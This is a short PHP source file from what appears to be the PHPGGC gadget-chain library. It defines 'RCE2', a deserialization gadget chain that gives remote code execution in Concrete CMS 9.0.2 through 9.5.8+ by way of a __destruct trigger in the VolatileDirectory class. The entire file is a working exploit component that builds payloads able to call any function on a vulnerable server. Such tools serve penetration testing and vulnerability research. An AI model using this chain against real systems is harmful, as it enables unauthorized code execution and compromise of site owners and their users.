<?php

namespace GadgetChain\ConcreteCMS;

class RCE2 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '9.0.2 <= 9.5.8+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Only uses classes of concrete5/core and illuminate/support.
    The request ends with an uncaught Error after the function has been called.';

    public function generate(array $parameters)
    {
        return new \Concrete\Core\File\Service\VolatileDirectory(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
